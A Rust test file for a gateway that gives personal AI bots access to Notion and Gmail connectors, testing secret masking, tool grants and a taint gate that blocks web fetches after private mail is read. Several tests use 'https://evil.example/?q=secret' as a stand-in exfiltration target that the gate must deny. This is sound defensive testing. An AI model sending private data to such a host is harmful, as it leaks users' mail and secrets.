use crate::bots_broker::tests::Rig;
use crate::bots_broker::tests::{caller, rig, share, Tree, TOKEN};
use crate::bots_fence::BotRunFence;
use crate::bots_gateway::{serve_lines, tools_op, TurnStart, BRAIN_UNSUPPORTED, NOT_A_BOT_RUN};
use crate::late_emit::Events;
use notchling_events::{Event, FieldValue, MemorySink, Salt};
use notchling_local_api::Tier;
use notchling_work::bots::personal::gateway::Upstream;
use notchling_work::bots::personal::session_marks::{MarkKey, SessionMarks};
use notchling_work::bots::personal::taint::{RunMarks, GUARD_UNSAVED};
use notchling_work::bots::personal::turns::RunGuard;
use serde_json::{json, Value};
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};

#[test]
fn each_gateway_process_is_one_masked_run_of_its_own_bot() {
    let r = rig();
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        false,
    );
    assert_eq!(r.broker.granted_of("Personal", "assistant"), vec!["notion"]);
    assert!(r.broker.granted_of("Personal", "helper").is_empty());
    turn(&r, "assistant", true);
    turn(&r, "helper", true);
    let out = r
        .broker
        .gateway_call(
            700,
            "Personal",
            "assistant",
            "notion",
            "API-post-search",
            json!({"query": "plans"}),
        )
        .expect("call");
    let text = out.to_string();
    assert!(!text.contains(TOKEN));
    assert!(text.contains("[secret:notion-assistant]"));
    let (_, hits) = run_of(&r, 700).expect("run");
    assert_eq!(hits, vec!["notion-assistant".to_string()]);
    let other = r
        .broker
        .gateway_call(
            701,
            "Personal",
            "helper",
            "notion",
            "API-post-search",
            json!({}),
        )
        .expect_err("not shared with helper");
    assert_eq!(other.code, "tool_not_granted");
    let unread = r.broker.gateway_call(
        700,
        "Personal",
        "assistant",
        "gmail",
        "read_email",
        json!({}),
    );
    assert!(unread.is_err());
    r.broker.stop_bot("Personal", "assistant");
}

#[test]
fn the_fence_names_the_bot_of_a_process_under_its_home() {
    let homes = PathBuf::from("/data/bots/homes");
    let tree = Tree {
        cwd: HashMap::from([
            (40, homes.join("Personal/assistant")),
            (41, homes.join("Personal/assistant/memory")),
            (50, PathBuf::from("/Users/me/project")),
            (60, homes.clone()),
        ]),
        parent: HashMap::from([(42, 40)]),
    };
    let fence = BotRunFence::new(homes, Arc::new(tree));
    let want = Some(("Personal".to_string(), "assistant".to_string()));
    assert_eq!(fence.bot_of(40), want);
    assert_eq!(fence.bot_of(41), want);
    assert_eq!(fence.bot_of(42), want);
    assert_eq!(fence.bot_of(50), None);
    assert_eq!(fence.bot_of(60), None);
}

#[test]
fn a_caller_outside_any_bot_run_gets_no_tools() {
    let r = rig();
    let err = tools_op(&r.broker, &caller(50, Tier::Agent)).expect_err("refused");
    assert_eq!(
        err.data
            .as_ref()
            .and_then(|d| d.get("reason"))
            .and_then(Value::as_str),
        Some(NOT_A_BOT_RUN)
    );
}

struct Echo;

impl Upstream for Echo {
    fn tools(&self) -> Result<Vec<Value>, String> {
        Ok(vec![json!({"name": "notion__API-post-search"})])
    }
    fn call(&self, connector: &str, tool: &str, _arguments: &Value) -> Result<Value, String> {
        Ok(json!({"content": [{"type": "text", "text": format!("{connector} {tool}")}]}))
    }
}

#[test]
fn the_gateway_answers_each_request_line_on_stdout() {
    let input = [
        json!({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}}),
        json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        json!({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}),
        json!({"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "notion__API-post-search", "arguments": {}}}),
    ]
    .iter()
    .map(Value::to_string)
    .collect::<Vec<_>>()
    .join("\n");
    let mut out = Vec::new();
    assert_eq!(serve_lines(input.as_bytes(), &mut out, &Echo), 0);
    let lines: Vec<Value> = String::from_utf8(out)
        .expect("utf8")
        .lines()
        .map(|l| serde_json::from_str(l).expect("json"))
        .collect();
    assert_eq!(lines.len(), 3);
    assert_eq!(
        lines[1]["result"]["tools"][0]["name"],
        "notion__API-post-search"
    );
    assert_eq!(
        lines[2]["result"]["content"][0]["text"],
        "notion API-post-search"
    );
}

#[test]
fn a_value_in_a_connector_answer_raises_one_leak_notice_and_ending_rules_warn() {
    use crate::bots_secret_notices::{DAY_MS, ENDING_PREFIX, LEAK_PREFIX};
    use notchling_engine::inbox::Item;
    let r = rig();
    let told: Arc<std::sync::Mutex<Vec<Item>>> = Arc::default();
    let sink = told.clone();
    r.broker
        .bind_notices(Arc::new(move |item| sink.lock().expect("told").push(item)));
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        false,
    );
    turn(&r, "assistant", true);
    for _ in 0..2 {
        r.broker
            .gateway_call(
                800,
                "Personal",
                "assistant",
                "notion",
                "API-post-search",
                json!({}),
            )
            .expect("call");
    }
    let leaks: Vec<Item> = told.lock().expect("told").clone();
    assert_eq!(leaks.len(), 1);
    assert!(leaks[0].id.starts_with(LEAK_PREFIX));
    assert!(!format!("{}{}", leaks[0].title, leaks[0].detail).contains(TOKEN));
    assert_eq!(r.broker.tell_ending(), 0);
    r.broker
        .change_book(|b| b.rules[0].until_ms = Some(1_000 + 2 * DAY_MS))
        .expect("book");
    assert_eq!(r.broker.tell_ending(), 1);
    let last = told.lock().expect("told").last().cloned().expect("ending");
    assert!(last.id.starts_with(ENDING_PREFIX));
    assert!(last.title.contains('2'), "{}", last.title);
    r.broker.stop_bot("Personal", "assistant");
}

fn run_of(r: &Rig, pid: u32) -> Option<(bool, Vec<String>)> {
    let runs = r.broker.runs.lock().expect("runs");
    runs.get(&pid).map(|run| {
        let ctx = run.ctx.lock().expect("ctx");
        (ctx.marks.tainted, ctx.hits.iter().cloned().collect())
    })
}

fn search(r: &Rig, pid: u32) -> Result<Value, &'static str> {
    r.broker
        .gateway_call(
            pid,
            "Personal",
            "assistant",
            "notion",
            "API-post-search",
            json!({}),
        )
        .map_err(|e| e.code)
}

#[test]
fn an_owner_only_secret_works_in_the_owner_chat_and_not_in_a_routine() {
    let r = rig();
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        true,
    );
    let home = home_of("assistant");
    assert_eq!(search(&r, 900), Err(NOT_A_BOT_RUN));
    turn(&r, "assistant", true);
    assert!(search(&r, 900).is_ok());
    r.broker.end_turn(&home, TOKEN_OF_RUN);
    assert_eq!(search(&r, 900), Err(NOT_A_BOT_RUN));
    turn(&r, "assistant", false);
    assert_eq!(search(&r, 900), Err("secret_owner_turns_only"));
    assert_eq!(search(&r, 901), Err("secret_owner_turns_only"));
    r.broker.stop_bot("Personal", "assistant");
}

#[test]
fn a_codex_or_antigravity_brain_is_refused_connectors_with_a_reason() {
    let r = rig();
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        false,
    );
    let home = home_of("assistant");
    for tool in ["codex", "agy"] {
        begin(&r, &home, start(tool));
        assert_eq!(search(&r, 950), Err(BRAIN_UNSUPPORTED), "{tool}");
    }
    turn(&r, "assistant", true);
    assert!(search(&r, 950).is_ok());
    r.broker.stop_bot("Personal", "assistant");
}

const TOKEN_OF_RUN: u64 = 1;

fn home_of(bot: &str) -> PathBuf {
    PathBuf::from("homes").join("Personal").join(bot)
}

fn start(tool: &str) -> TurnStart<'_> {
    TurnStart {
        token: TOKEN_OF_RUN,
        owner: true,
        tool,
        resume: None,
        guard: RunGuard::default(),
    }
}

fn begin(r: &Rig, home: &Path, start: TurnStart<'_>) {
    r.broker.begin_turn(home, start).expect("begin");
}

fn turn(r: &Rig, bot: &str, owner: bool) {
    let start = TurnStart {
        owner,
        ..start("claude")
    };
    begin(r, &home_of(bot), start);
}

#[test]
fn a_run_that_read_outside_text_stays_marked_in_the_resumed_conversation() {
    let r = rig();
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        false,
    );
    share(
        &r.broker,
        "s2",
        "gmail-assistant",
        "assistant",
        "gmail",
        false,
    );
    let home = home_of("assistant");
    let told: Arc<Mutex<Vec<(String, String, RunMarks)>>> = Arc::default();
    let sink = told.clone();
    r.broker
        .bind_tainted(Arc::new(move |o: &str, b: &str, marks| {
            sink.lock().expect("told").push((o.into(), b.into(), marks));
            true
        }));
    let marks = SessionMarks::new(&r.data.join("bots"), "Personal", "assistant");
    let chat = |turn: &'static str, resume: Option<&'static str>, marks: RunMarks| TurnStart {
        resume,
        guard: RunGuard {
            turn: Some(turn),
            marks,
        },
        ..start("claude")
    };
    begin(&r, &home, chat("t1", Some("s-1"), RunMarks::default()));
    r.broker
        .gateway_call(
            960,
            "Personal",
            "assistant",
            "gmail",
            "read_email",
            json!({}),
        )
        .expect("read mail");
    assert_eq!(run_of(&r, 960).map(|(t, _)| t), Some(true));
    assert_eq!(
        *told.lock().expect("told"),
        vec![(
            "Personal".to_string(),
            "assistant".to_string(),
            RunMarks::GUARDED
        )]
    );
    r.broker.end_turn(&home, TOKEN_OF_RUN);
    assert_eq!(run_of(&r, 960), None);
    let session = MarkKey::Session("s-1".into());
    for key in [MarkKey::Turn("t1".into()), session.clone()] {
        assert_eq!(marks.of(&[key]), RunMarks::GUARDED);
    }
    let kept = marks.of(&[session]);
    begin(&r, &home, chat("t2", Some("s-1"), kept));
    assert!(fetch_of(&r, "https://evil.example/").is_some());
    search(&r, 961).expect("search");
    assert_eq!(run_of(&r, 961).map(|(t, _)| t), Some(true));
    r.broker.end_turn(&home, TOKEN_OF_RUN);
    begin(&r, &home, chat("t3", None, RunMarks::default()));
    search(&r, 962).expect("search");
    assert_eq!(run_of(&r, 962).map(|(t, _)| t), Some(false));
    assert!(fetch_of(&r, "https://evil.example/").is_none());
    r.broker.stop_bot("Personal", "assistant");
}

fn logged(r: &Rig) -> Arc<MemorySink> {
    let sink = Arc::new(MemorySink::new());
    r.broker
        .bind_events(Events::fixed(sink.clone(), Salt([3; 32])));
    sink
}

fn steps(sink: &MemorySink) -> Vec<&'static str> {
    let step = |e: &Event| match e.fields.get("step") {
        Some(FieldValue::Name(step)) => Some(*step),
        _ => None,
    };
    sink.events().iter().filter_map(step).collect()
}

#[test]
fn text_is_kept_back_and_logged_when_the_memory_mark_or_the_gate_cannot_be_saved() {
    let r = rig();
    share(
        &r.broker,
        "s2",
        "gmail-assistant",
        "assistant",
        "gmail",
        false,
    );
    let sink = logged(&r);
    let saves = Arc::new(Mutex::new(false));
    let can = saves.clone();
    r.broker.bind_tainted(Arc::new(move |_: &str, _: &str, _| {
        *can.lock().expect("can")
    }));
    let read = |pid: u32| {
        let (bot, tool) = ("assistant", "read_email");
        r.broker
            .gateway_call(pid, "Personal", bot, "gmail", tool, json!({}))
            .map(|_| ())
            .map_err(|e| e.code)
    };
    turn(&r, "assistant", true);
    assert_eq!(read(970), Err(GUARD_UNSAVED));
    assert_eq!(run_of(&r, 970).map(|(t, _)| t), Some(false));
    *saves.lock().expect("saves") = true;
    let gates = r.data.join("bots").join("fetch");
    std::fs::remove_dir_all(&gates).expect("no gates");
    std::fs::write(&gates, "").expect("a file where the gates go");
    assert_eq!(read(970), Err(GUARD_UNSAVED));
    assert_eq!(steps(&sink), ["text_withheld", "text_withheld"]);
    std::fs::remove_file(&gates).expect("the folder can be made again");
    assert_eq!(read(970), Ok(()));
    assert!(fetch_of(&r, "https://evil.example/").is_some());
    assert_eq!(steps(&sink).len(), 2);
    r.broker.stop_bot("Personal", "assistant");
}

#[test]
fn a_run_does_not_start_when_its_gate_cannot_be_written() {
    let r = rig();
    let sink = logged(&r);
    let gates = r.data.join("bots").join("fetch");
    std::fs::create_dir_all(r.data.join("bots")).expect("bots");
    std::fs::write(&gates, "").expect("a file where the gates go");
    let marked = TurnStart {
        guard: RunGuard {
            turn: Some("t1"),
            marks: RunMarks::GUARDED,
        },
        ..start("claude")
    };
    let home = home_of("assistant");
    for start in [marked, start("claude")] {
        let refused = r.broker.begin_turn(&home, start).expect_err("no gate");
        assert_eq!(refused.code, GUARD_UNSAVED);
        assert_eq!(r.broker.turn_of("Personal", "assistant"), None);
    }
    assert_eq!(steps(&sink), ["start_refused", "start_refused"]);
    std::fs::remove_file(&gates).expect("the folder can be made again");
    turn(&r, "assistant", true);
    assert!(r.broker.turn_of("Personal", "assistant").is_some());
}

#[test]
fn text_that_comes_after_the_run_ended_is_kept_back() {
    let r = Arc::new(rig());
    share(
        &r.broker,
        "s2",
        "gmail-assistant",
        "assistant",
        "gmail",
        false,
    );
    turn(&r, "assistant", true);
    let slow = Arc::clone(&r);
    let late = std::thread::spawn(move || {
        let (bot, tool, slow_one) = ("assistant", "read_email", json!({"q": "slow"}));
        slow.broker
            .gateway_call(975, "Personal", bot, "gmail", tool, slow_one)
            .map(|_| ())
            .map_err(|e| e.code)
    });
    let until = std::time::Instant::now() + std::time::Duration::from_secs(10);
    while run_of_live(&r, 975).is_none() {
        assert!(std::time::Instant::now() < until, "the call never began");
        std::thread::yield_now();
    }
    let next = TurnStart {
        token: TOKEN_OF_RUN + 1,
        ..start("claude")
    };
    begin(&r, &home_of("assistant"), next);
    assert_eq!(late.join().expect("join"), Err(NOT_A_BOT_RUN));
    assert!(r.broker.turn_marks("Personal", "assistant").is_clean());
    assert!(fetch_of(&r, "https://evil.example/").is_none());
    r.broker.stop_bot("Personal", "assistant");
}

fn run_of_live(r: &Rig, pid: u32) -> Option<u64> {
    let runs = r.broker.runs.lock().expect("runs");
    runs.get(&pid).map(|run| run.token)
}

#[test]
fn a_process_that_moves_into_another_bots_home_keeps_its_first_bot() {
    let homes = PathBuf::from("/data/bots/homes");
    let tree = Tree {
        cwd: HashMap::from([
            (10, homes.join("Personal/assistant")),
            (11, homes.join("Personal/helper")),
        ]),
        parent: HashMap::from([(11, 10), (10, 1)]),
    };
    let fence = BotRunFence::new(homes, Arc::new(tree));
    assert_eq!(
        fence.bot_of(11),
        Some(("Personal".to_string(), "assistant".to_string()))
    );
    assert!(fence.descends_from(11, 10));
    assert!(!fence.descends_from(10, 11));
}

#[test]
fn a_web_fetch_after_private_mail_goes_only_to_listed_hosts_until_the_turn_ends() {
    let r = rig();
    share(
        &r.broker,
        "s2",
        "gmail-assistant",
        "assistant",
        "gmail",
        false,
    );
    let home = home_of("assistant");
    let bots = r.data.join("bots");
    let fetch = |url: &str| {
        crate::hook_bots::fetch_answer(
            &bots,
            "Personal/assistant",
            Some(
                &json!({"hook_event_name": "PreToolUse", "tool_name": "WebFetch",
                "tool_input": {"url": url}}),
            ),
        )
    };
    turn(&r, "assistant", true);
    assert!(fetch("https://evil.example/").is_none());
    r.broker
        .gateway_call(
            960,
            "Personal",
            "assistant",
            "gmail",
            "read_email",
            json!({}),
        )
        .expect("read mail");
    let denied = fetch("https://evil.example/?q=secret").expect("denied");
    assert_eq!(
        denied["hookSpecificOutput"]["permissionDecision"], "deny",
        "{denied}"
    );
    assert!(fetch("https://gmail.googleapis.com/x").is_none());
    r.broker.end_turn(&home, TOKEN_OF_RUN);
    assert!(fetch("https://evil.example/").is_none());
}

#[test]
fn a_new_process_in_the_same_turn_keeps_the_turns_marks() {
    let r = rig();
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        false,
    );
    share(
        &r.broker,
        "s2",
        "gmail-assistant",
        "assistant",
        "gmail",
        false,
    );
    turn(&r, "assistant", true);
    search(&r, 980).expect("search");
    assert_eq!(run_of(&r, 980).map(|(t, _)| t), Some(false));
    r.broker
        .gateway_call(
            980,
            "Personal",
            "assistant",
            "gmail",
            "read_email",
            json!({}),
        )
        .expect("read mail");
    search(&r, 981).expect("search");
    assert_eq!(run_of(&r, 981).map(|(t, _)| t), Some(true));
    r.broker.runs.lock().expect("runs").clear();
    search(&r, 982).expect("search");
    assert_eq!(run_of(&r, 982).map(|(t, _)| t), Some(true));
    r.broker.stop_bot("Personal", "assistant");
}

#[test]
fn a_slow_call_holds_up_no_other_call_and_no_turn_end() {
    let r = Arc::new(rig());
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        false,
    );
    share(
        &r.broker,
        "s2",
        "gmail-assistant",
        "assistant",
        "gmail",
        false,
    );
    turn(&r, "assistant", true);
    search(&r, 990).expect("warm");
    let slow = Arc::clone(&r);
    let hung = std::thread::spawn(move || {
        slow.broker.gateway_call(
            990,
            "Personal",
            "assistant",
            "notion",
            "API-post-search",
            json!({"q": "hang"}),
        )
    });
    std::thread::sleep(std::time::Duration::from_millis(300));
    let started = std::time::Instant::now();
    r.broker
        .gateway_call(
            991,
            "Personal",
            "assistant",
            "gmail",
            "read_email",
            json!({}),
        )
        .expect("read mail");
    r.broker.end_turn(&home_of("assistant"), TOKEN_OF_RUN);
    assert!(
        started.elapsed() < std::time::Duration::from_secs(2),
        "{:?}",
        started.elapsed()
    );
    r.broker.stop_bot("Personal", "assistant");
    assert!(hung.join().expect("join").is_err());
}

fn fetch_of(r: &Rig, url: &str) -> Option<Value> {
    crate::hook_bots::fetch_answer(
        &r.data.join("bots"),
        "Personal/assistant",
        Some(
            &json!({"hook_event_name": "PreToolUse", "tool_name": "WebFetch",
            "tool_input": {"url": url}}),
        ),
    )
}

#[test]
fn a_clean_call_that_ends_last_keeps_the_gate_closed() {
    let r = Arc::new(rig());
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        false,
    );
    share(
        &r.broker,
        "s2",
        "gmail-assistant",
        "assistant",
        "gmail",
        false,
    );
    turn(&r, "assistant", true);
    search(&r, 1001).expect("warm");
    let slow = Arc::clone(&r);
    let clean = std::thread::spawn(move || {
        slow.broker.gateway_call(
            1001,
            "Personal",
            "assistant",
            "notion",
            "API-post-search",
            json!({"q": "slow"}),
        )
    });
    std::thread::sleep(std::time::Duration::from_millis(200));
    r.broker
        .gateway_call(
            1002,
            "Personal",
            "assistant",
            "gmail",
            "read_email",
            json!({}),
        )
        .expect("read mail");
    assert!(fetch_of(&r, "https://evil.example/").is_some());
    clean.join().expect("join").expect("slow call");
    assert!(fetch_of(&r, "https://evil.example/").is_some());
    r.broker.stop_bot("Personal", "assistant");
}

#[test]
fn a_call_that_ends_after_the_turn_leaves_no_gate() {
    let r = Arc::new(rig());
    share(
        &r.broker,
        "s1",
        "notion-assistant",
        "assistant",
        "notion",
        false,
    );
    share(
        &r.broker,
        "s2",
        "gmail-assistant",
        "assistant",
        "gmail",
        false,
    );
    turn(&r, "assistant", true);
    r.broker
        .gateway_call(
            1011,
            "Personal",
            "assistant",
            "gmail",
            "read_email",
            json!({}),
        )
        .expect("read mail");
    assert!(fetch_of(&r, "https://evil.example/").is_some());
    let slow = Arc::clone(&r);
    let late = std::thread::spawn(move || {
        slow.broker.gateway_call(
            1011,
            "Personal",
            "assistant",
            "notion",
            "API-post-search",
            json!({"q": "slow"}),
        )
    });
    std::thread::sleep(std::time::Duration::from_millis(200));
    r.broker.end_turn(&home_of("assistant"), TOKEN_OF_RUN);
    let _ = late.join().expect("join");
    assert!(fetch_of(&r, "https://evil.example/").is_none());
    r.broker.stop_bot("Personal", "assistant");
}

fn chat(turn: &'static str, resume: Option<&'static str>, marks: RunMarks) -> TurnStart<'static> {
    TurnStart {
        resume,
        guard: RunGuard {
            turn: Some(turn),
            marks,
        },
        ..start("claude")
    }
}

fn session_marks(r: &Rig, session: &str) -> RunMarks {
    let marks = SessionMarks::new(&r.data.join("bots"), "Personal", "assistant");
    marks.of(&[MarkKey::Session(session.into())])
}

#[test]
fn a_web_page_read_before_private_mail_shuts_the_web_in_that_turn_and_after_it() {
    let r = rig();
    share(
        &r.broker,
        "s2",
        "gmail-assistant",
        "assistant",
        "gmail",
        false,
    );
    let home = home_of("assistant");
    let find = |pid: u32| {
        let (bot, tool) = ("assistant", "search_emails");
        r.broker
            .gateway_call(pid, "Personal", bot, "gmail", tool, json!({}))
    };
    begin(&r, &home, chat("t1", Some("s-1"), RunMarks::default()));
    assert!(fetch_of(&r, "https://hostile.example/").is_none());
    assert!(r.broker.turn_marks("Personal", "assistant").tainted);
    find(990).expect("search mail");
    assert!(fetch_of(&r, "https://evil.example/?q=secret").is_some());
    r.broker.end_turn(&home, TOKEN_OF_RUN);
    let kept = session_marks(&r, "s-1");
    assert_eq!(kept, RunMarks::GUARDED);
    begin(&r, &home, chat("t2", Some("s-1"), kept));
    assert!(fetch_of(&r, "https://evil.example/?q=secret").is_some());
    r.broker.end_turn(&home, TOKEN_OF_RUN);
    begin(&r, &home, chat("t3", None, RunMarks::default()));
    find(991).expect("search mail");
    assert_eq!(run_of(&r, 991).map(|(t, _)| t), Some(false));
    assert!(fetch_of(&r, "https://fine.example/").is_none());
    r.broker.stop_bot("Personal", "assistant");
}

#[test]
fn a_bot_that_only_reads_web_pages_goes_on_reading_them() {
    let r = rig();
    let home = home_of("assistant");
    begin(&r, &home, chat("t1", Some("s-1"), RunMarks::default()));
    for _ in 0..2 {
        assert!(fetch_of(&r, "https://news.example/").is_none());
    }
    r.broker.end_turn(&home, TOKEN_OF_RUN);
    let kept = session_marks(&r, "s-1");
    assert_eq!(kept, RunMarks::OUTSIDE);
    begin(&r, &home, chat("t2", Some("s-1"), kept));
    assert!(fetch_of(&r, "https://news.example/").is_none());
}

#[test]
fn text_handed_to_a_run_marks_its_session_or_is_kept_back() {
    let r = rig();
    let home = home_of("assistant");
    let give = || {
        r.broker
            .text_given("Personal", "assistant", RunMarks::GUARDED)
            .map_err(|e| e.code)
    };
    assert_eq!(give(), Err(GUARD_UNSAVED));
    let clean = r
        .broker
        .text_given("Personal", "assistant", RunMarks::default());
    assert!(clean.is_ok());
    begin(&r, &home, chat("t1", Some("s-1"), RunMarks::default()));
    let folder = r.data.join("bots").join("session-marks");
    std::fs::write(&folder, "").expect("a file where the marks go");
    assert_eq!(give(), Err(GUARD_UNSAVED));
    std::fs::remove_file(&folder).expect("the folder can be made again");
    assert_eq!(give(), Ok(()));
    assert!(fetch_of(&r, "https://evil.example/").is_some());
    assert_eq!(session_marks(&r, "s-1"), RunMarks::GUARDED);
}
